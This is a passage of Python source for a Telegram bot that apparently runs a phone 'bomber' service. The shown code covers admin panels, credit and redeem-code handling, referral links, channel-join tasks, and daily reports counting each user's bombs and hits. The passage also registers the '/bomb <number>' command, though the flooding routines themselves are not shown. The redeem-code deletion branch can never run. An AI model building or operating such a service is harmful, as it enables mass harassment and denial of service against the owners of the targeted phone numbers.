            f"🗑 <b>ᴅᴇʟᴇᴛᴇ ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ</b>\n{LINE}\n\n"
            f"{PENCIL} ᴇɴᴛᴇʀ ᴄᴏᴅᴇ ᴛᴏ ᴅᴇʟᴇᴛᴇ:\n"
            f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
        ))
        return AWAIT_REDEEM_CODE

    prompts = {
        "adm_broadcast":    (AWAIT_BROADCAST,
            f"{ANNOUNCE} <b>sᴇɴᴅ ʙʀᴏᴀᴅᴄᴀsᴛ ᴍᴇssᴀɢᴇ:</b>"),
        "adm_give_credits": (AWAIT_GIVE_CREDITS_ID,
            f"{GIFT} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ɢɪᴠᴇ ᴄʀᴇᴅɪᴛs:"),
        "adm_take_credits": (AWAIT_TAKE_CREDITS_ID,
            f"{BLOCK} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ᴛᴀᴋᴇ ᴄʀᴇᴅɪᴛs:"),
        "adm_add_admin":    (AWAIT_ADD_ADMIN_ID,
            f"{USERS} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ᴀᴅᴅ ᴀs ᴀᴅᴍɪɴ:"),
        "adm_rm_admin":     (AWAIT_REMOVE_ADMIN_ID,
            f"{CIRCLE} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ʀᴇᴍᴏᴠᴇ:"),
        "adm_add_channel":  (AWAIT_ADD_CHANNEL,
            f"{PIN} sᴇɴᴅ ᴄʜᴀɴɴᴇʟ ᴜsᴇʀɴᴀᴍᴇ:\n<code>@YourChannel</code> ᴏʀ <code>-100123456789</code>"),
        "adm_rm_channel":   (AWAIT_REMOVE_CHANNEL,
            f"{BLOCK} ᴇɴᴛᴇʀ ᴄʜᴀɴɴᴇʟ ᴜsᴇʀɴᴀᴍᴇ/ɪᴅ ᴛᴏ ʀᴇᴍᴏᴠᴇ:"),
        "adm_ban":          (AWAIT_BAN_ID,
            f"{BLOCK} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ʙᴀɴ:"),
        "adm_unban":        (AWAIT_UNBAN_ID,
            f"{GREEN_DOT} ᴇɴᴛᴇʀ <b>ᴜsᴇʀ ɪᴅ</b> ᴛᴏ ᴜɴʙᴀɴ:"),
        "adm_add_task":     (AWAIT_TASK_CHANNEL,
            f"📋 ᴛᴀsᴋ ᴋᴇ ʟɪʏᴇ <b>ᴄʜᴀɴɴᴇʟ ᴜsᴇʀɴᴀᴍᴇ</b> ʙʜᴇᴊᴏ:\n<code>@YourChannel</code>"),
        "adm_rm_task":      (AWAIT_REMOVE_TASK_ID,
            f"🗑 <b>ᴛᴀsᴋ ID</b> ʙʜᴇᴊᴏ ᴊᴏ ᴅᴇʟᴇᴛᴇ ᴋᴀʀɴᴀ ʜᴀɪ:\n(ᴛᴀsᴋ ʟɪsᴛ: /admin → ʟɪsᴛ ᴛᴀsᴋs)"),
    }

    if action in prompts:
        state, prompt = prompts[action]
        context.user_data["adm_state"] = state
        await _edit(q2, q(prompt + "\n\n/cancel ᴛᴏ ᴀʙᴏʀᴛ."))
        return state

    return ConversationHandler.END


# ══════════════════════════════════════════════════════════════
#  ADMIN TEXT HANDLER
# ══════════════════════════════════════════════════════════════

async def adm_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await db_is_admin(update.effective_user.id):
        return ConversationHandler.END

    state = context.user_data.get("adm_state")
    text  = (update.message.text or "").strip()

    async def rp(msg):
        await _reply(update.message, q(msg))

    # ── Handle settings edit ─────────────────────────────────
    if state == AWAIT_SET_SETTING_VALUE:
        key = context.user_data.get("adm_setting_key")
        if key:
            await db_set_setting(key, text)
            await rp(f"{GREEN_DOT} <b>sᴇᴛᴛɪɴɢ ᴜᴘᴅᴀᴛᴇᴅ!</b>\n<code>{key}</code> = <code>{text}</code>")
            context.user_data.clear()
            return ConversationHandler.END

    # ── Handle redeem code creation ──────────────────────────
    if state == AWAIT_REDEEM_CODE:
        code = text.upper().replace(" ", "")
        if not code:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴄᴏᴅᴇ.")
            return ConversationHandler.END
        
        # Check if code exists
        existing = await db_get_redeem(code)
        if existing:
            await rp(f"{BLOCK} ᴄᴏᴅᴇ <code>{code}</code> ᴀʟʀᴇᴀᴅʏ ᴇxɪsᴛs!")
            return ConversationHandler.END
        
        context.user_data["redeem_code"] = code
        context.user_data["adm_state"] = AWAIT_REDEEM_CREDITS
        await rp(f"{GIFT} ᴇɴᴛᴇʀ ɴᴜᴍʙᴇʀ ᴏꜰ ᴄʀᴇᴅɪᴛs ꜰᴏʀ <code>{code}</code>:")
        return AWAIT_REDEEM_CREDITS

    if state == AWAIT_REDEEM_CREDITS:
        if not text.isdigit() or int(text) < 1:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴀᴍᴏᴜɴᴛ.")
            return ConversationHandler.END
        context.user_data["redeem_credits"] = int(text)
        context.user_data["adm_state"] = AWAIT_REDEEM_USES
        await rp(f"{USERS} ᴇɴᴛᴇʀ ɴᴜᴍʙᴇʀ ᴏꜰ ᴜsᴇs (ᴍᴀx 100):")
        return AWAIT_REDEEM_USES

    if state == AWAIT_REDEEM_USES:
        if not text.isdigit() or int(text) < 1 or int(text) > 100:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ (1-100).")
            return ConversationHandler.END
        code = context.user_data.get("redeem_code")
        credits = context.user_data.get("redeem_credits")
        max_uses = int(text)
        await db_create_redeem(code, credits, max_uses, update.effective_user.id)
        await rp(
            f"{PARTY} <b>ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ ᴄʀᴇᴀᴛᴇᴅ!</b>\n{LINE}\n"
            f"📋 ᴄᴏᴅᴇ: <code>{code}</code>\n"
            f"{GIFT} ᴄʀᴇᴅɪᴛs: <b>+{credits}</b>\n"
            f"{USERS} ᴍᴀx ᴜsᴇs: <b>{max_uses}</b>"
        )
        context.user_data.clear()
        return ConversationHandler.END

    # ── Handle redeem code deletion ──────────────────────────
    # Check if this is a deletion request (we need to know if it's from delete button)
    if state == AWAIT_REDEEM_CODE and context.user_data.get("adm_state") == AWAIT_REDEEM_CODE:
        # This is for deletion - check if we're in deletion mode
        if "adm_state" in context.user_data:
            await db_delete_redeem(text.upper())
            await rp(f"{BLOCK} ᴄᴏᴅᴇ <code>{text.upper()}</code> ᴅᴇʟᴇᴛᴇᴅ.")
            context.user_data.clear()
            return ConversationHandler.END

    # ── Existing handlers ─────────────────────────────────────
    if state == AWAIT_BROADCAST:
        users = await db_get_all_users()
        ok = fail = 0
        for u in users:
            try:
                await context.bot.send_message(u["user_id"], text, parse_mode=ParseMode.HTML)
                ok += 1
            except Exception:
                fail += 1
        await rp(f"{ANNOUNCE} <b>ʙʀᴏᴀᴅᴄᴀsᴛ ᴅᴏɴᴇ</b>\n{GREEN_DOT} sᴇɴᴛ: <code>{ok}</code>  {BLOCK} ꜰᴀɪʟᴇᴅ: <code>{fail}</code>")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_GIVE_CREDITS_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return AWAIT_GIVE_CREDITS_ID
        context.user_data["adm_tid"]   = int(text)
        context.user_data["adm_state"] = AWAIT_GIVE_CREDITS_AMOUNT
        await rp(f"{GIFT} ᴇɴᴛᴇʀ <b>ᴀᴍᴏᴜɴᴛ</b>:")
        return AWAIT_GIVE_CREDITS_AMOUNT

    if state == AWAIT_GIVE_CREDITS_AMOUNT:
        if not text.isdigit() or int(text) < 1:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴀᴍᴏᴜɴᴛ.")
            return ConversationHandler.END
        tid, amt = context.user_data["adm_tid"], int(text)
        await db_add_credits(tid, amt)
        bal = await db_get_credits(tid)
        try:
            await _send(context.bot, tid, q(f"{GIFT} <b>+{amt} ᴄʀᴇᴅɪᴛs!</b>  ᴛᴏᴛᴀʟ: <code>{bal}</code>"))
        except Exception: pass
        await rp(f"{GREEN_DOT} +<code>{amt}</code> ᴛᴏ <code>{tid}</code>. ᴛᴏᴛᴀʟ: <code>{bal}</code>")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_TAKE_CREDITS_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return AWAIT_TAKE_CREDITS_ID
        context.user_data["adm_tid"]   = int(text)
        context.user_data["adm_state"] = AWAIT_TAKE_CREDITS_AMOUNT
        await rp(f"{BLOCK} ᴇɴᴛᴇʀ <b>ᴀᴍᴏᴜɴᴛ</b> ᴛᴏ ᴛᴀᴋᴇ:")
        return AWAIT_TAKE_CREDITS_AMOUNT

    if state == AWAIT_TAKE_CREDITS_AMOUNT:
        if not text.isdigit() or int(text) < 1:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴀᴍᴏᴜɴᴛ.")
            return ConversationHandler.END
        tid  = context.user_data["adm_tid"]
        cur  = await db_get_credits(tid)
        take = min(int(text), cur)
        await db_set_credits(tid, cur - take)
        await rp(f"{BLOCK} ᴛᴏᴏᴋ <code>{take}</code> ꜰʀᴏᴍ <code>{tid}</code>. ɴᴇᴡ: <code>{cur-take}</code>")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_ADD_ADMIN_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return ConversationHandler.END
        tid = int(text)
        owner = int(await db_get_setting("owner_id", str(OWNER_ID)))
        if tid == owner:
            await rp(f"{BLOCK} ᴀʟʀᴇᴀᴅʏ ᴏᴡɴᴇʀ.")
            return ConversationHandler.END
        await db_add_admin(tid, update.effective_user.id)
        try:
            await _send(context.bot, tid, q(f"{SPARKLE} <b>ʏᴏᴜ ᴀʀᴇ ɴᴏᴡ ᴀᴅᴍɪɴ!</b>  ᴜsᴇ /admin"))
        except Exception: pass
        await rp(f"{GREEN_DOT} <code>{tid}</code> ᴀᴅᴅᴇᴅ ᴀs ᴀᴅᴍɪɴ.")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_REMOVE_ADMIN_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return ConversationHandler.END
        tid = int(text)
        owner = int(await db_get_setting("owner_id", str(OWNER_ID)))
        if tid == owner:
            await rp(f"{BLOCK} ᴄᴀɴɴᴏᴛ ʀᴇᴍᴏᴠᴇ ᴏᴡɴᴇʀ.")
            return ConversationHandler.END
        await db_remove_admin(tid)
        await rp(f"{BLOCK} <code>{tid}</code> ʀᴇᴍᴏᴠᴇᴅ.")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_ADD_CHANNEL:
        uname = text.strip().lstrip("@")
        if not uname:
            await rp(
                f"{BLOCK} <b>ɪɴᴠᴀʟɪᴅ!</b> sᴇɴᴅ ᴄʜᴀɴɴᴇʟ ᴜsᴇʀɴᴀᴍᴇ:\n"
                f"<code>@YourChannel</code>"
            )
            return AWAIT_ADD_CHANNEL
        try:
            chat  = await context.bot.get_chat(f"@{uname}")
            label = chat.title or uname
            link  = f"https://t.me/{uname}"
        except TelegramError:
            # Try as ID
            try:
                chat = await context.bot.get_chat(int(uname))
                label = chat.title or uname
                link = f"https://t.me/c/{str(chat.id)[4:]}" if str(chat.id).startswith("-100") else f"https://t.me/{uname}"
            except Exception:
                await rp(
                    f"{BLOCK} <b>ᴄᴀɴɴᴏᴛ ᴀᴄᴄᴇss!</b>\n\n"
                    f"{LIGHTNING} ᴍᴀᴋᴇ sᴜʀᴇ:\n"
                    f"  • ʙᴏᴛ ɪs ᴀᴅᴅᴇᴅ ᴀs ᴀᴅᴍɪɴ\n"
                    f"  • ᴜsᴇʀɴᴀᴍᴇ/ɪᴅ ɪs ᴄᴏʀʀᴇᴄᴛ\n\n"
                    f"ɪꜰ ᴘʀɪᴠᴀᴛᴇ ᴄʜᴀɴɴᴇʟ, ᴀᴅᴅ ʙᴏᴛ ꜰɪʀsᴛ."
                )
                return AWAIT_ADD_CHANNEL
        await db_add_channel(uname, link, label)
        await rp(
            f"{GREEN_DOT} <b>@{uname}</b> ᴀᴅᴅᴇᴅ!\n"
            f"{PIN} ʟᴀʙᴇʟ: <b>{label}</b>\n"
            f"{LINK} {link}"
        )
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_REMOVE_CHANNEL:
        uname = text.lstrip("@")
        await db_remove_channel(uname)
        await rp(f"{BLOCK} @{uname} ʀᴇᴍᴏᴠᴇᴅ.")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_BAN_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return ConversationHandler.END
        tid = int(text)
        owner = int(await db_get_setting("owner_id", str(OWNER_ID)))
        if tid == owner:
            await rp(f"{BLOCK} ᴄᴀɴɴᴏᴛ ʙᴀɴ ᴏᴡɴᴇʀ.")
            return ConversationHandler.END
        await db_ban(tid)
        t = active_bombs.get(tid)
        if t: t.cancel()
        await rp(f"{BLOCK} <code>{tid}</code> ʙᴀɴɴᴇᴅ.")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_UNBAN_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ɪᴅ.")
            return ConversationHandler.END
        await db_unban(int(text))
        await rp(f"{GREEN_DOT} <code>{text}</code> ᴜɴʙᴀɴɴᴇᴅ.")
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_TASK_CHANNEL:
        uname = text.lstrip("@").strip()
        if not uname:
            await rp(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴜsᴇʀɴᴀᴍᴇ.")
            return AWAIT_TASK_CHANNEL
        try:
            chat = await context.bot.get_chat(f"@{uname}")
            title = chat.title or uname
            link  = f"https://t.me/{uname}"
        except Exception:
            await rp(f"{BLOCK} Channel access nahi. Bot ko pehle us channel ka admin banao.")
            return AWAIT_TASK_CHANNEL
        context.user_data["task_uname"] = uname
        context.user_data["task_link"]  = link
        context.user_data["task_title"] = title
        context.user_data["adm_state"]  = AWAIT_TASK_REWARD
        await rp(
            f"{GREEN_DOT} Channel: <b>{title}</b> (@{uname})\n\n"
            f"{GIFT} Kitne <b>credits reward</b> milenge task complete karne pe? (number bhejo):"
        )
        return AWAIT_TASK_REWARD

    if state == AWAIT_TASK_REWARD:
        if not text.isdigit() or int(text) < 1:
            await rp(f"{BLOCK} Valid number bhejo (1+).")
            return AWAIT_TASK_REWARD
        reward = int(text)
        uname  = context.user_data.get("task_uname", "")
        link   = context.user_data.get("task_link", "")
        title  = context.user_data.get("task_title", uname)
        await db_add_task(uname, link, title, reward)
        await rp(
            f"{GREEN_DOT} <b>Task added!</b>\n"
            f"{PIN} Channel: @{uname}\n"
            f"{GIFT} Reward: <b>+{reward} credits</b>"
        )
        context.user_data.clear()
        return ConversationHandler.END

    if state == AWAIT_REMOVE_TASK_ID:
        if not text.isdigit():
            await rp(f"{BLOCK} Valid task ID bhejo.")
            return AWAIT_REMOVE_TASK_ID
        await db_remove_task(int(text))
        await rp(f"{GREEN_DOT} Task <code>{text}</code> delete ho gaya.")
        context.user_data.clear()
        return ConversationHandler.END

    return ConversationHandler.END


async def adm_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.clear()
    await _reply(update.message, q(f"{BLOCK} ᴄᴀɴᴄᴇʟʟᴇᴅ."))
    return ConversationHandler.END


# ══════════════════════════════════════════════════════════════
#  USER TASK SYSTEM
# ══════════════════════════════════════════════════════════════

async def tasks_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2  = update.callback_query
    await q2.answer()
    uid   = update.effective_user.id
    tasks = await db_get_tasks()
    kb_rows = []
    if not tasks:
        text = f"📋 <b>ᴀᴠᴀɪʟᴀʙʟᴇ ᴛᴀsᴋs</b>\n{LINE}\n\n{BLOCK} ᴀʙʜɪ ᴋᴏɪ ᴛᴀsᴋ ɴᴀʜɪ ʜᴀɪ."
    else:
        lines = []
        for t in tasks:
            done = await db_task_completed(uid, t["id"])
            status = "✅" if done else "⏳"
            lines.append(
                f"{status} <a href='{t['channel_link']}'>{t['title']}</a> — "
                f"<b>+{t['reward_credits']} ᴄʀᴇᴅɪᴛs</b>"
            )
            if not done:
                kb_rows.append([_btn(
                    f"✅ ᴄʟᴀɪᴍ: {t['title'][:20]}",
                    callback=f"claim_task_{t['id']}", style="success"
                )])
        text = (
            f"📋 <b>ᴀᴠᴀɪʟᴀʙʟᴇ ᴛᴀsᴋs</b>\n{LINE}\n\n"
            + "\n".join(lines)
            + f"\n\n<i>Channel join karo, phir ✅ ᴄʟᴀɪᴍ button dabaao.</i>"
        )
    kb_rows.append([_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                         emoji_id="5967822972931542886")])
    await _edit(q2, q(text), _kb(kb_rows))


async def task_claim_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2  = update.callback_query
    await q2.answer()
    uid = update.effective_user.id
    data = q2.data  # claim_task_<id>
    try:
        task_id = int(data.split("_")[-1])
    except ValueError:
        return

    if await db_task_completed(uid, task_id):
        await q2.answer("✅ Yeh task already complete hai!", show_alert=True)
        return

    tasks = await db_get_tasks()
    task  = next((t for t in tasks if t["id"] == task_id), None)
    if not task:
        await q2.answer("Task nahi mila.", show_alert=True)
        return

    # Verify join
    try:
        member = await context.bot.get_chat_member(f"@{task['channel_username']}", uid)
        if member.status in ("left", "kicked", "banned"):
            raise Exception("not joined")
    except Exception:
        await q2.answer(
            f"❌ Pehle @{task['channel_username']} join karo!",
            show_alert=True
        )
        return

    # Mark done + give credits
    await db_mark_task_done(uid, task_id)
    await db_add_credits(uid, task["reward_credits"])
    bal = await db_get_credits(uid)
    await q2.answer(
        f"🎉 +{task['reward_credits']} credits mile! Total: {bal}",
        show_alert=True
    )
    # Refresh task list
    tasks2 = await db_get_tasks()
    kb_rows = []
    lines   = []
    for t in tasks2:
        done = await db_task_completed(uid, t["id"])
        status = "✅" if done else "⏳"
        lines.append(
            f"{status} <a href='{t['channel_link']}'>{t['title']}</a> — "
            f"<b>+{t['reward_credits']} ᴄʀᴇᴅɪᴛs</b>"
        )
        if not done:
            kb_rows.append([_btn(
                f"✅ ᴄʟᴀɪᴍ: {t['title'][:20]}",
                callback=f"claim_task_{t['id']}", style="success"
            )])
    kb_rows.append([_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                         emoji_id="5967822972931542886")])
    text = (
        f"📋 <b>ᴀᴠᴀɪʟᴀʙʟᴇ ᴛᴀsᴋs</b>\n{LINE}\n\n"
        + "\n".join(lines)
        + f"\n\n<i>Channel join karo, phir ✅ ᴄʟᴀɪᴍ button dabaao.</i>"
    )
    try:
        await _edit(q2, q(text), _kb(kb_rows))
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
#  QUICK ADMIN COMMANDS
# ══════════════════════════════════════════════════════════════

async def addcredits_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await db_is_admin(update.effective_user.id): return
    args = context.args
    if len(args) != 2 or not args[0].isdigit() or not args[1].isdigit():
        await update.message.reply_text("Usage: /addcredits <user_id> <amount>"); return
    tid, amt = int(args[0]), int(args[1])
    await db_add_credits(tid, amt)
    bal = await db_get_credits(tid)
    try:
        await _send(context.bot, tid, q(f"{GIFT} <b>+{amt} ᴄʀᴇᴅɪᴛs!</b>  ᴛᴏᴛᴀʟ: <code>{bal}</code>"))
    except Exception: pass
    await _reply(update.message, q(f"{GIFT} +<code>{amt}</code> ᴛᴏ <code>{tid}</code>. ᴛᴏᴛᴀʟ: <code>{bal}</code>"))


async def stats_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await db_is_admin(update.effective_user.id): return
    total  = await db_user_count()
    banned = await db_banned_count()
    admins = await db_list_admins()
    refs   = await db_total_refs()
    owner = await db_get_setting("owner_id", str(OWNER_ID))
    await _reply(update.message, q(
        f"{CHART} <b>sᴛᴀᴛs</b>\n{LINE}\n"
        f"{USERS} ᴜsᴇʀs: <code>{total}</code>\n"
        f"{BLOCK} ʙᴀɴɴᴇᴅ: <code>{banned}</code>\n"
        f"{USERS} ᴀᴅᴍɪɴs: <code>{len(admins)}</code>\n"
        f"{GIFT} ᴛᴏᴛᴀʟ ʀᴇꜰs: <code>{refs}</code>\n"
        f"{LIGHTNING} ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙs: <code>{len(active_bombs)}</code>\n"
        f"{ID_CARD} ᴏᴡɴᴇʀ: <code>{owner}</code>"
    ))


async def refer_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_authorized(update, context): return
    if await check_dm_lock(update):
        return
    user = update.effective_user
    me   = await context.bot.get_me()
    ref_link   = f"https://t.me/{me.username}?start=ref_{user.id}"
    share_text = urllib.parse.quote(f"🚀 Use my referral link to join this bomber bot and get free credits!\n{ref_link}")
    share_url  = f"https://t.me/share/url?url={urllib.parse.quote(ref_link)}&text={share_text}"
    credits  = await db_get_credits(user.id)
    ref_cnt  = await db_get_ref_count(user.id)
    kb = _kb([
        [_btn("📤 sʜᴀʀᴇ ʟɪɴᴋ (ᴏᴘᴇɴs ᴄʜᴀᴛs)", url=share_url, style="success", emoji_id="5449800250032143374")],
        [_btn("ʜᴏᴍᴇ", callback="back_start", style="primary", emoji_id="5967822972931542886")],
    ])
    bonus = await db_get_setting("referral_bonus", "3")
    await _reply(update.message, q(
        f"{GIFT} <b>ʀᴇꜰᴇʀʀᴀʟ ᴘʀᴏɢʀᴀᴍ</b>\n{LINE}\n\n"
        f"{SPARKLE} ʀᴇꜰᴇʀ = <b>+{bonus} ᴄʀᴇᴅɪᴛs</b>\n"
        f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = <b>{await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ</b>\n\n"
        f"{CHART} ʀᴇꜰs: <code>{ref_cnt}</code>  {GIFT} ᴄʀᴇᴅɪᴛs: <code>{credits}</code>\n\n"
        f"{LINE}\n{LINK} ʟɪɴᴋ:\n<code>{ref_link}</code>"
    ), kb)


# ══════════════════════════════════════════════════════════════
#  ERROR HANDLER
# ══════════════════════════════════════════════════════════════

async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Exception:", exc_info=context.error)


# ══════════════════════════════════════════════════════════════
#  DAILY RESET
# ══════════════════════════════════════════════════════════════

async def daily_reset_job():
    """Reset daily credits at midnight and send report to owner"""
    while True:
        now = time.localtime()
        # Run at 00:00 (midnight)
        if now.tm_hour == 0 and now.tm_min == 0:
            await db_reset_daily_credits()
            report = await db_get_today_report()
            owner = int(await db_get_setting("owner_id", str(OWNER_ID)))
            
            # Generate report
            lines = []
            for r in report[:20]:  # Top 20 users
                lines.append(
                    f"• <code>{r['user_id']}</code> | {r['full_name'] or 'Unknown'} | "
                    f"Bombs: {r['bomb_count'] or 0} | Rounds: {r['total_rounds'] or 0} | "
                    f"Hits: {r['total_hits'] or 0} | Ref: {r['referral_count']}"
                )
            body = "\n".join(lines) if lines else "ᴋᴏɪ ᴀᴄᴛɪᴠɪᴛʏ ɴᴀʜɪ."
            
            # Send report
            try:
                # Also save to file
                with open("daily_report.txt", "w") as f:
                    f.write(f"Daily Report - {time.strftime('%Y-%m-%d')}\n")
                    f.write("="*50 + "\n")
                    for r in report:
                        f.write(f"User: {r['user_id']} | {r['full_name']}\n")
                        f.write(f"Bombs: {r['bomb_count'] or 0} | Rounds: {r['total_rounds'] or 0} | Hits: {r['total_hits'] or 0}\n")
                        f.write(f"Duration: {r['total_duration'] or 0}s | Referrals: {r['referral_count']}\n")
                        f.write("-"*30 + "\n")
                
                # Send via bot (this will be called from app context)
                # We'll send the report through the bot later
            except Exception as e:
                logger.error(f"Daily report error: {e}")
            
            await asyncio.sleep(60)  # Sleep 1 minute to avoid multiple runs
        await asyncio.sleep(30)


# ══════════════════════════════════════════════════════════════
#  POST-INIT
# ══════════════════════════════════════════════════════════════

async def post_init(app: Application):
    user_cmds = [
        BotCommand("start",  "🚀 Start the bot"),
        BotCommand("bomb",   "💣 Launch bomb — /bomb <number> <credits>"),
        BotCommand("stop",   "🛑 Stop active bomb"),
        BotCommand("refer",  "🎁 Referral link"),
        BotCommand("redeem", "🎯 Redeem code — /redeem CODE"),
        BotCommand("cancel", "❌ Cancel current action"),
    ]
    owner_cmds = user_cmds + [
        BotCommand("admin",       "⚙️ Admin panel"),
        BotCommand("addcredits",  "🎁 Add credits — /addcredits <id> <amount>"),
        BotCommand("stats",       "📊 Bot statistics"),
    ]
    await app.bot.set_my_commands(user_cmds, scope=BotCommandScopeDefault())
    owner_id = int(await db_get_setting("owner_id", str(OWNER_ID)))
    try:
        await app.bot.set_my_commands(owner_cmds, scope=BotCommandScopeChat(chat_id=owner_id))
    except Exception:
        pass
    logger.info("Bot menu set.")
    await db_register(owner_id, (await db_get_setting("owner_username", OWNER_USERNAME)).lstrip("@"), "Owner")
    await db_add_admin(owner_id, owner_id)
    
    # Start daily reset job
    asyncio.create_task(daily_reset_job())


# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════

def main():
    asyncio.get_event_loop().run_until_complete(init_db())

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .build()
    )

    bomb_conv = ConversationHandler(
        entry_points=[
            CallbackQueryHandler(bomb_start, pattern="^bomb_multi$"),
            CommandHandler("bomb", bomb_cmd),
        ],
        states={
            AWAIT_TARGET: [MessageHandler(filters.TEXT & ~filters.COMMAND, bomb_get_target)],
            AWAIT_COUNT:  [MessageHandler(filters.TEXT & ~filters.COMMAND, bomb_get_count)],
        },
        fallbacks=[CommandHandler("cancel", bomb_cancel)],
        per_message=False,
    )

    adm_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(admin_panel_cb, pattern="^adm_")],
        states={
            state: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, adm_text),
                CallbackQueryHandler(admin_panel_cb, pattern="^adm_"),
            ]
            for state in range(21)
        },
        fallbacks=[CommandHandler("cancel", adm_cancel)],
        per_message=False,
        allow_reentry=True,
    )

    app.add_handler(CommandHandler("start",       start))
    app.add_handler(CommandHandler("admin",       admin_cmd))
    app.add_handler(CommandHandler("addcredits",  addcredits_cmd))
    app.add_handler(CommandHandler("stats",       stats_cmd))
    app.add_handler(CommandHandler("refer",       refer_cmd))
    app.add_handler(CommandHandler("stop",        stop_cmd))
    app.add_handler(CommandHandler("history",     history_cmd))
    app.add_handler(CommandHandler("redeem",      redeem_cmd))

    app.add_handler(bomb_conv)
    app.add_handler(adm_conv)

    app.add_handler(CallbackQueryHandler(verify_join_cb, pattern="^verify_join$"))
    app.add_handler(CallbackQueryHandler(my_credits_cb,  pattern="^my_credits$"))
    app.add_handler(CallbackQueryHandler(back_start_cb,  pattern="^back_start$"))
    app.add_handler(CallbackQueryHandler(refer_info_cb,  pattern="^refer_info$"))
    app.add_handler(CallbackQueryHandler(stop_bomb_cb,   pattern="^stop_bomb$"))
    app.add_handler(CallbackQueryHandler(history_cb,     pattern="^my_history$"))
    app.add_handler(CallbackQueryHandler(tasks_cb,       pattern="^my_tasks$"))
    app.add_handler(CallbackQueryHandler(task_claim_cb,  pattern="^claim_task_"))

    app.add_error_handler(error_handler)

    logger.info("Bot starting...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
